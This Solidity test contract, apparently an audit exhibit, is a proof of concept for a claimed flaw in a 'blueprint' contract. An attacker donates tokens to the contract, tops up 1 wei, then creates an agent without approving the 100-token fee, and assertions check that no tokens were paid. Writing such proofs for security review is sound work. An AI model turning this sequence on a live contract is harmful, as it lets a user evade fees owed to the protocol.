// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L01_r2 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(attacker, 2000e18);
        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        // attacker donates tokens directly to the blueprint (the "inflation")
        vm.startPrank(attacker);
        mockToken.transfer(address(blueprint), 1000e18);
        // top up 1 wei (real transfer happens)
        mockToken.approve(address(blueprint), 1);
        blueprint.userTopUp(address(mockToken), 1);
        vm.stopPrank();

        uint256 attackerBalBefore = mockToken.balanceOf(attacker);
        uint256 feeBalBefore = mockToken.balanceOf(feeWallet);

        // attacker attempts free agent creation relying on inflated credit,
        // giving NO approval for the 100e18 cost
        vm.startPrank(attacker);
        blueprint.createAgentWithToken(
            bytes32(uint256(0xdead)), "proposal", address(0), "https://server", address(mockToken)
        );
        vm.stopPrank();

        // harmful outcome claimed: agent created with no tokens paid
        assertEq(
            mockToken.balanceOf(attacker), attackerBalBefore, "attacker paid tokens (no free creation)"
        );
        assertEq(mockToken.balanceOf(feeWallet), feeBalBefore, "fee wallet received tokens (no free creation)");
    }
}

